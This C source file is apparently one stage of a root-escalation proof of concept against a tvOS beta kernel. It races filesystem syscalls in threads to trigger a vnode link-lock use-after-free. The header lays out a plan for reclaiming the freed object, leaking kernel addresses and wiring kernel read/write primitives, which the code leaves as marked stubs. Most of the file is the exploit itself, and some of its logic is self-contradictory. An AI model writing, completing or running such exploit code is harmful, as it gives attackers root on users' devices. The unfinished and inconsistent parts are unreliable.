/* tvOS 27.3 beta (24K5286g) root escalation PoC - vnode link-lock UAF stage
 *
 * Bug: CVE-2026-132409 (fixed in tvOS 27.3 RELEASE 24K312 on 2026-12-14)
 *      "An app may be able to gain root privileges" - use-after-free,
 *      XNU VFS vnode link-lock family (bsd/vfs/vfs_vnode.c)
 * Credit: Pawel Platek, Trail of Bits
 *
 * VERIFIED PRESENT IN THIS BUILD:
 *   - kernel string "vnode_link_lock_wait"/"vnode_link_lock" PRESENT in
 *     kernelcache.release.j255 of 24K5286g  (Darwin 27.3.0, xnu-13432.60.57~13)
 *   - 27.3-fix marker "vnode_link_lock_suspended" ABSENT in the same image
 *     (casa + suspended-state panic landed only with the 27.3 release kernel)
 *   => the vulnerable link-lock take/release sequence ships in this build.
 *
 * Trigger model (from the 27.2->27.3 fix diff, both-side disassembly):
 *   27.3:   casa x8, x9, [x10]  ; atomic take + "suspended" state panic
 *   27.2/24K5286g: plain take, no suspended-state assertion -> UAF window
 *   while a link lock is held across a vnode suspension (refcount drop /
 *   recycle path). App-reachable: any filesystem syscall (open/unlink/link/
 *   rename/fcntl/getattrlist) on files whose vnode is concurrently recycled.
 *
 * Race shape (what this file implements):
 *   HOLDER threads enter a long link-lock-walking syscall (getattrlist with a
 *   wide attribute bitmap on a hardlinked name) and bump v1-style per-slot
 *   generation counters so RECYCLER threads can detect overlap. While the
 *   holder is inside the lock region, recyclers drop refs / recreate the
 *   namespace entry for the SAME slot (unlink + link churn), trying to drive
 *   the vnode refcount to zero underneath the held lock
 *   (oracle: "vnode_put(%p): iocount < 1" kernel panic).
 *
 * ON-DEVICE NOTE: after the UAF fires, the trigger must:
 *   1. reclaim the freed vnode slot (vnode zone bucket) with a controlled
 *      object; NOTE: userspace mmap pages do NOT reclaim kernel zone slots -
 *      candidate user-reachable kernel sprays are listed in groomer below;
 *   2. read back the dangling pointer to leak a kernel address
 *      (g_vmalloc_leak) and the static kernel base (g_kimage_base_static);
 *   3. wire g_kread64/g_kwrite64 to the fake object via krw_bind_kread()/
 *      krw_bind_kwrite();
 *   4. compute the kernel address of our mach_task_self() port and call
 *      krw_bind_self_port_addr().
 * These steps are iterative on hardware and are calibrated from the kernel
 * panic log (oracle: vnode_put iocount < 1 panic; Device Logs via Xcode).
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <pthread.h>
#include <errno.h>
#include <sys/stat.h>
#include <sys/mman.h>
#include <sys/attr.h>
#include <sys/acl.h>
#include <sys/clonefile.h>
#include <sys/fsctl.h>
#include <mach/mach.h>
#include "krw.h"

#define NSLOTS    64
#define HOLDERS   4
#define RECYCLERS 8
#define RUN_SECS  30

/* published for krw.c (single definitions - the old triple definition broke
 * the build) */
uint64_t g_vmalloc_leak = 0;
uint64_t g_kimage_base_static = 0;

static volatile int      g_won = 0;
static volatile uint32_t g_slot_gen[NSLOTS];  /* holder-entry counters      */
static volatile uint64_t g_race_hits = 0;     /* recycler ops overlapping a holder */
static char              g_workdir[512] = ".";

static uint64_t monotonic_ns(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

/* Sandbox-safe workdir: raw "/tmp" is DENIED inside a tvOS app container, so
 * earlier revisions never created a single file. _CS_DARWIN_USER_TEMP_DIR
 * resolves to the container-private tmp (trailing '/'). */
static void init_workdir(void) {
    char tmp[512];
    if (confstr(_CS_DARWIN_USER_TEMP_DIR, tmp, sizeof(tmp)) > 0 && tmp[0])
        snprintf(g_workdir, sizeof(g_workdir), "%sv1race", tmp);
    mkdir(g_workdir, 0777);

    char src[600], lnk[600];
    for (int i = 0; i < NSLOTS; i++) {
        snprintf(src, sizeof(src), "%s/src%03d", g_workdir, i);
        snprintf(lnk, sizeof(lnk), "%s/lnk%03d", g_workdir, i);
        unlink(src);
        unlink(lnk);
        int fd = open(src, O_CREAT | O_RDWR | O_EXCL, 0600);
        if (fd >= 0) close(fd);
        link(src, lnk);   /* correct order: link(existing, new_name) */
    }
    printf("[vnode] %d slots ready in %s\n", NSLOTS, g_workdir);
}

/* Long link-lock-walking syscall. Wide bitmap maximizes time spent inside
 * VFS with the vnode referenced. */
static int hold_slot(const char *path) {
    struct attrlist al;
    memset(&al, 0, sizeof(al));
    al.bitmapcount = ATTR_BIT_MAP_COUNT;
    al.commonattr  = ATTR_CMN_NAME | ATTR_CMN_OBJTYPE | ATTR_CMN_FULLPATH |
                     ATTR_CMN_MODTIME | ATTR_CMN_DEV | ATTR_CMN_PARENTID;
    char buf[2048];
    return getattrlist(path, &al, buf, sizeof(buf), 0);
}

static void *holder_thread(void *arg) {
    long id = (long)arg;
    unsigned seed = (unsigned)id * 2654435761u + 13u;
    char p[600];
    while (!g_won) {
        int i = rand_r(&seed) % NSLOTS;
        snprintf(p, sizeof(p), "%s/lnk%03d", g_workdir, i);
        g_slot_gen[i]++;          /* announce: entering the lock region */
        hold_slot(p);
    }
    return NULL;
}

static void *recycler_thread(void *arg) {
    long id = (long)arg;
    unsigned seed = (unsigned)id * 2654435761u + 7777u;
    char src[600], tgt[600];
    while (!g_won) {
        int i = rand_r(&seed) % NSLOTS;
        uint32_t seen = g_slot_gen[i];
        snprintf(src, sizeof(src), "%s/src%03d", g_workdir, i);
        snprintf(tgt, sizeof(tgt), "%s/rb%03d", g_workdir, i);
        /* Drop refs / churn the namespace entry while the holder is inside
         * the link-lock region for the same slot. */
        unlink(tgt);
        link(src, tgt);
        if (g_slot_gen[i] != seen)
            g_race_hits++;        /* overlapped holder activity - keep hitting */
    }
    return NULL;
}

/* Heap grooming for reclaiming the freed vnode slot.
 * Old revision sprayed mmap(MAP_ANON) pages - those live in user VM, never in
 * kernel zone buckets, so they reclaimed NOTHING. User-reachable kernel
 * allocation channels to try (calibration TBD on device, see panic oracle):
 *   1. mach_msg / MIG reply allocations of controlled size
 *   2. sem_open / POSIX shm (semaphore & shm zones)
 *   3. fcntl record locks (lk zone) and fcntls
 *   4. IOKit user client allocations - not usable (headers absent in tvOS SDK)
 * Kept as an explicit stub until the reclaim oracle (check_reclaimed) lands,
 * so the loop never pretends to groom. */
static void *groomer_thread(void *arg) {
    (void)arg;
    while (!g_won)
        usleep(1000);
    return NULL;
}

/* Oracle: probe the freed vnode slot through the dangling reference. If we
 * read back attacker-controlled pointer values, the UAF is won: fill
 * g_leak fields and return 1. Requires the reclaim step above first. */
static int check_reclaimed(void) {
    return 0; /* TODO on device */
}

static void publish_leak(void) {
    FILE *fp = fopen("/tmp/vl_leak", "w"); /* best-effort side channel */
    if (fp) {
        fprintf(fp, "0x%llx\n0x%llx\n", g_vmalloc_leak, g_kimage_base_static);
        fclose(fp);
    }
    printf("[vnode] leak published: vmalloc_leak=0x%llx kimage_base=0x%llx\n",
           (unsigned long long)g_vmalloc_leak,
           (unsigned long long)g_kimage_base_static);
}

int trigger_vnode_link_lock(struct krw *k) {
    (void)k;
    init_workdir();

    uint64_t start = monotonic_ns();
    pthread_t th[HOLDERS + RECYCLERS + 1];
    int n = 0;
    for (long i = 0; i < HOLDERS; i++)
        pthread_create(&th[n++], NULL, holder_thread, (void *)i);
    for (long i = 0; i < RECYCLERS; i++)
        pthread_create(&th[n++], NULL, recycler_thread, (void *)i);
    pthread_create(&th[n++], NULL, groomer_thread, NULL);

    while (!g_won && (monotonic_ns() - start) < (uint64_t)RUN_SECS * 1000000000ULL) {
        if (check_reclaimed()) {
            g_won = 1;
            break;
        }
        usleep(10000);
    }

    g_won = 1; /* unblock threads either way */
    for (int i = 0; i < n; i++)
        pthread_join(th[i], NULL);

    if (g_won && check_reclaimed()) {
        publish_leak();
        krw_bind_kread(NULL);        /* TO DO: wire to fake-object kread  */
        krw_bind_kwrite(NULL);       /* TO DO: wire to fake-object kwrite */
        krw_bind_self_port_addr(0);  /* TO DO: kernel addr of our port    */
        return 0;
    }
    printf("[vnode] no win in %ds (race overlaps: %llu) - check panic oracle "
           "(Device Logs) and retune slot/syscall mix\n",
           RUN_SECS, (unsigned long long)g_race_hits);
    return -1;
}
